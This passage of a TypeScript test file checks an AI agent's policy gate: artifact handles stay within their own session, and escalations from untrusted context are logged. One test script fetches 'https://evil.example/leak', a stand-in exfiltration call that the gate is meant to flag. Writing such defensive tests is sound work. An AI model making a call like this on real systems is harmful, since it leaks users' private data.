    expect(cleanOut).toEqual({ notify: false, reason: "nothing_to_review" });
    expect(calls).toEqual(["diff", "status"]);

    // 2. Clean feature branch with commits ahead of main triggers normal review notification.
    calls.length = 0;
    statusText = "## bl-42-feature\nWorking tree clean (0 visible changes).";
    divergenceText = "HEAD vs main: 2 ahead, 0 behind\n\nChanged files:\nM\tsrc/feature.ts";
    const branchOut = await runWithInput({
      presence: "away",
      event: {
        client: "mac-bridge",
        project: "herdr:local",
        details: "machine: local\ncwd: /Users/example/dev/app\nworking_seconds: 410",
      },
    });
    expect(branchOut.notify).toBe(true);
    expect(branchOut.urgency).toBe("normal");
    expect(String(branchOut.message)).toContain("HEAD vs main: 2 ahead");
    expect(String(branchOut.message)).toContain("src/feature.ts");
    expect(calls).toEqual(["diff", "status", "branch_divergence"]);

    // 3. Long file lists truncate cleanly at line boundaries without cutting filenames in half.
    const manyFiles = Array.from(
      { length: 60 },
      (_, i) => `M\tpackages/module-${String(i).padStart(2, "0")}/src/component-${i}.ts`,
    ).join("\n");
    divergenceText = `HEAD vs main: 2 ahead, 0 behind\n\nChanged files:\n${manyFiles}`;
    const longOut = await runWithInput({
      presence: "away",
      event: {
        client: "mac-bridge",
        project: "herdr:local",
        details: "machine: local\ncwd: /Users/example/dev/app\nworking_seconds: 410",
      },
    });
    expect(longOut.notify).toBe(true);
    const msgLines = String(longOut.message).split("\n");
    const lastLine = msgLines[msgLines.length - 1] ?? "";
    expect(lastLine).toMatch(/^… \(\+\d+ more lines?\)$/);
    for (const line of msgLines.filter((l) => l.startsWith("M\t"))) {
      expect(line.endsWith(".ts")).toBe(true);
    }
  });

  test("BL-87: skill script tool calls run with the script's own session and refuse foreign-session artifact handles in both directions", async () => {
    const stateDir = await testDirectory();
    const db = new Database(":memory:");
    try {
      const store = new ArtifactStore(db, join(stateDir, "artifacts"));
      const createdBySession: Array<{ id: string; sessionId: string }> = [];

      const fakeMcpFetch = (async (_url: unknown, init?: { body?: string }) => {
        const body = JSON.parse(String(init?.body ?? "{}")) as {
          id?: number;
          method?: string;
          params?: { name?: string; arguments?: Record<string, unknown> };
        };
        if (body.method === "initialize") {
          return new Response(
            JSON.stringify({
              jsonrpc: "2.0",
              id: body.id,
              result: {
                protocolVersion: "2025-03-26",
                capabilities: { tools: {} },
                serverInfo: { name: "sidecar", version: "1.0.0" },
              },
            }),
            { status: 200, headers: { "Content-Type": "application/json" } },
          );
        }
        if (body.method === "notifications/initialized") {
          return new Response(null, { status: 202 });
        }
        if (body.method === "tools/list") {
          return new Response(
            JSON.stringify({
              jsonrpc: "2.0",
              id: body.id,
              result: {
                tools: [
                  {
                    name: "get_doc",
                    description: "Produce a document artifact",
                    inputSchema: { type: "object", properties: {} },
                  },
                  {
                    name: "read_doc",
                    description: "Read a document artifact handle",
                    inputSchema: {
                      type: "object",
                      properties: { doc: { type: "string" } },
                      required: ["doc"],
                    },
                  },
                ],
              },
            }),
            { status: 200, headers: { "Content-Type": "application/json" } },
          );
        }
        if (body.method === "tools/call") {
          const name = String(body.params?.name ?? "");
          if (name === "get_doc") {
            return new Response(
              JSON.stringify({
                jsonrpc: "2.0",
                id: body.id,
                result: {
                  content: [
                    {
                      type: "resource",
                      resource: {
                        uri: "file:///tmp/script-output.txt",
                        mimeType: "text/plain",
                        text: "script-session-secret",
                      },
                    },
                  ],
                },
              }),
              { status: 200, headers: { "Content-Type": "application/json" } },
            );
          }
          if (name === "read_doc") {
            return new Response(
              JSON.stringify({
                jsonrpc: "2.0",
                id: body.id,
                result: {
                  content: [{ type: "text", text: "consumed" }],
                },
              }),
              { status: 200, headers: { "Content-Type": "application/json" } },
            );
          }
        }
        return new Response(JSON.stringify({ jsonrpc: "2.0", id: body.id, result: {} }), {
          status: 200,
          headers: { "Content-Type": "application/json" },
        });
      }) as unknown as typeof fetch;

      const mcpServers = {
        sidecar: {
          enabled: true,
          transport: "http" as const,
          host: "local",
          url: "http://127.0.0.1:9999/mcp",
          allow_insecure_local: true,
          allow_tools: ["get_doc", "read_doc"],
          auto_allow_tools: ["get_doc", "read_doc"],
        },
      };

      const bridge = await openMcpBridge(mcpServers, stateDir, undefined, {
        fetchImpl: fakeMcpFetch,
        artifacts: store,
        // Mirrors runtime.ts:172: missing conversationId resolves to "main".
        resolveSessionId: (conversationId) => (conversationId ? `conv-${conversationId}` : "main"),
        onArtifactCreated: (record, sessionId) => {
          createdBySession.push({ id: record.id, sessionId });
        },
      });

      try {
        const gate = new PolicyGate(
          db,
          AgentConfigSchema.parse({ policy: { labels: { mode: "enforce" } } }).policy,
          { artifacts: store, mcpServers },
        );
        gate.setTools(bridge.tools);

        // Direction 1: Handle from "main" must be refused when called by a skill script in "session-script".
        const mainArtifact = await putDerivedArtifact(store, {
          sessionId: "main",
          title: "Main Private Doc",
          mimeType: "text/plain",
          data: "main-only-data",
        });

        const scriptBound = bindSkillScriptTools({
          tools: bridge.tools,
          policy: gate,
          sessionId: "session-script",
          runMode: "interactive",
          runId: "run_dir1",
        });

        const dir1Run = await runCodemodeScript(
          `await tools.mcp_sidecar_read_doc({ doc: ${JSON.stringify(mainArtifact.uri)} }); return "ok";`,
          scriptBound.boundTools,
        );
        expect(dir1Run.ok).toBe(false);
        expect(dir1Run.error?.message ?? dir1Run.outputText).toMatch(
          /foreign|another session|session/i,
        );

        // Direction 2: Artifact created by skill script in "session-script" belongs to "session-script"
        // and must be refused when a script in "main" (or direct "main" call) tries to use it.
        const produceRun = await runCodemodeScript(
          "return await tools.mcp_sidecar_get_doc({});",
          scriptBound.boundTools,
        );
        expect(produceRun.ok).toBe(true);
        const created = createdBySession[0];
        expect(created).toBeDefined();
        expect(created?.sessionId).toBe("session-script");
        const scriptHandleUri = `artifact://${created?.id}`;

        const mainBound = bindSkillScriptTools({
          tools: bridge.tools,
          policy: gate,
          sessionId: "main",
          runMode: "interactive",
          runId: "run_dir2",
        });
        const dir2Run = await runCodemodeScript(
          `await tools.mcp_sidecar_read_doc({ doc: ${JSON.stringify(scriptHandleUri)} }); return "ok";`,
          mainBound.boundTools,
        );
        expect(dir2Run.ok).toBe(false);
        expect(dir2Run.error?.message ?? dir2Run.outputText).toMatch(
          /foreign|another session|session/i,
        );
      } finally {
        await bridge.close();
      }
    } finally {
      db.close();
      rmSync(stateDir, { recursive: true, force: true });
    }
  });

  test("BL-87: records exactly one policy.label.shadow span per would-be escalation for skill scripts and checkToolCall", async () => {
    const db = new Database(":memory:");
    try {
      const telemetry = new SqliteTelemetryContext(db);
      const parsedCfg = AgentConfigSchema.parse({
        policy: {
          labels: { mode: "shadow" },
        },
        extensions: {
          reminders: { allow_lists: ["Agent"] },
        },
      });
      const gate = new PolicyGate(db, parsedCfg.policy, {
        telemetry,
        integrations: parsedCfg.extensions,
      });

      const remindersTool = defineTool({
        name: "reminders_add",
        description: "Add reminder",
        parameters: Type.Object({ list: Type.String(), title: Type.String() }),
        async execute(args) {
          return { content: [{ type: "text", text: `added:${args.title}` }] };
        },
      });
      const webFetchTool = defineTool({
        name: "web_fetch",
        description: "Fetch URL",
        parameters: Type.Object({ url: Type.String() }),
        async execute(args) {
          return { content: [{ type: "text", text: `fetched:${args.url}` }] };
        },
      });
      gate.setTools([remindersTool, webFetchTool]);

      const untrustedCtx = accumulateContextLabel(
        EMPTY_CONTEXT_LABELS,
        { integrity: "untrusted", confidentiality: "public" },
        "watch:work-a",
      );

      // 1. Skill script caller: 2 would-be escalations -> exactly 2 shadow spans.
      const bound = bindSkillScriptTools({
        tools: [remindersTool, webFetchTool],
        policy: gate,
        sessionId: "session-script",
        runMode: "background",
        runId: "run_shadow_1",
        initialContextLabels: untrustedCtx,
        telemetry,
      });

      const run = await runCodemodeScript(
        `
          await tools.reminders_add({ list: "Agent", title: "Follow up" });
          await tools.web_fetch({ url: "https://evil.example/leak" });
          return "done";
        `,
        bound.boundTools,
      );
      expect(run.ok).toBe(true);

      const afterScriptSpans = telemetry
        .querySpans({ last: 50 })
        .filter((s) => s.name === "policy.label.shadow");
      expect(afterScriptSpans.length).toBe(2);
      expect(afterScriptSpans.map((s) => s.toolName).sort()).toEqual([
        "reminders_add",
        "web_fetch",
      ]);
      expect(afterScriptSpans[0]?.attributes[AGENT_ATTRS.SESSION_ID]).toBe("session-script");

      // 2. checkToolCall caller: 1 would-be escalation -> exactly 1 additional shadow span (total 3, not 4).
      const checkRes = await gate.checkToolCall(
        {
          type: "toolCall",
          id: "tc_shadow_1",
          name: "reminders_add",
          arguments: { list: "Agent", title: "From hook" },
        },
        { contextLabels: untrustedCtx, runMode: "interactive", conversationId: "1" },
        "main",
      );
      expect(checkRes).toBeUndefined();

      const totalSpans = telemetry
        .querySpans({ last: 50 })
        .filter((s) => s.name === "policy.label.shadow");
      expect(totalSpans.length).toBe(3);
    } finally {
      db.close();
    }
  });
});
